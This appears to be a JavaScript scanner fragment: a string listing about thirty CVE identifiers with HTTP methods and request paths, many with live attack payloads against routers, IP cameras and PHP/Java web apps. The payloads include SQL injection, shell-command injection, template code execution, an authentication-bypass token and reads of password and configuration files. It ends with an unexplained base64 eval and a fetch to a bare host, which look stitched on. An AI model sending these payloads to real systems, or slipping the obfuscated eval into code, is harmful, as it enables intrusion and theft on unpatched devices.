const rows = `
cve-2014-2321	GET	/web_shell_cmd.gch
cve-2017-17731	GET	/plus/recommend.php?action=&aid=1&_FILES[type][tmp_name]=%27%20or%20mid=@%27%20/*!50000union*//*!50000select*/1,2,3,md5(x7k2q9),5,6,7,8,9%23@%27+&_FILES[type][name]=1.jpg&_FILES[type][type]=application/octet-stream&_FILES[type][size]=4294
cve-2017-7921	GET	/system/deviceInfo?auth=YWRtaW46MTEK
cve-2017-7925	GET	/current_config/passwd
cve-2018-13317	GET	/password.htm
cve-2018-19127	GET	/data/cache_template/rss.tpl.php
cve-2018-6910	GET	/include/downmix.inc.php
cve-2018-7700	GET	/tag_test_action.php?url=a&token=&partcode={dede:field%20name=%27source%27%20runphp=%27yes%27}echo%20md5%28%22CVE-2018-7700%22%29%3B{/dede:field}
cve-2019-19822	GET	/config.dat
cve-2019-19824	POST	/boafrm/formSysCmd
cve-2019-7543	POST	/kindeditor/php/demo.php
cve-2019-7543-2	POST	/php/demo.php
cve-2019-9632	POST	/CDGServer3/ClientAjax
cve-2020-10973	GET	/backupsettings.dat
cve-2020-10987	POST	/goform/setUsbUnload
cve-2020-12124	GET	/cgi-bin/live_api.cgi?page=x7k2q9&id=x7k2q9&ip=;id;
cve-2020-12127	GET	/cgi-bin/ExportAllSettings.sh
cve-2020-13945	POST	/apisix/admin/routes
cve-2020-22208	GET	/plus/ajax_street.php?act=alphabet&x=11�%27%20union%20select%201,2,3,concat(0x3C2F613E20),5,6,7,md5(x7k2q9),9%20from%20qs_admin%23
cve-2020-22209	GET	/plus/ajax_common.php?act=hotword&query=aa%錦%27%20union%20select%201,md5(x7k2q9),3%23%27
cve-2020-22210	GET	/plus/ajax_officebuilding.php?act=key&key=錦%27%20a<>nd%201=2%20un<>ion%20sel<>ect%201,2,3,md5(x7k2q9),5,6,7,8,9%23
cve-2020-22211	GET	/plus/ajax_street.php?act=key&key=%E9%8C%A6%27%20union%20select%201,2,3,4,5,6,7,md5(x7k2q9),9%23
cve-2020-23814	POST	/xxl-job-admin/jobgroup/save
cve-2020-23814-2	POST	/xxl-job-admin/jobgroup/pageList
cve-2021-21745	GET	/goform/goform_get_cmd_process?cmd=psw_fail_num_str
cve-2021-29441	POST	/nacos/v1/cs/configs?dataId=nacos.cfg.dataIdfoo&group=foo&content=helloWorld
cve-2021-29442	GET	/nacos/v1/cs/ops/derby?sql=select+st.tablename+from+sys.systables+st
cve-2021-31755	POST	/goform/setmac
cve-2021-36260	PUT	/SDK/webLanguage
cve-2021-37305	GET	/jeecg-boot/sys/user/querySysUser?username=admin
`;
eval(atob("YWxlcnQoMSk7YWxlcnQoMik7"));
fetch("http://t/papi/esearch/data/devops/dubboApi/debug/method");
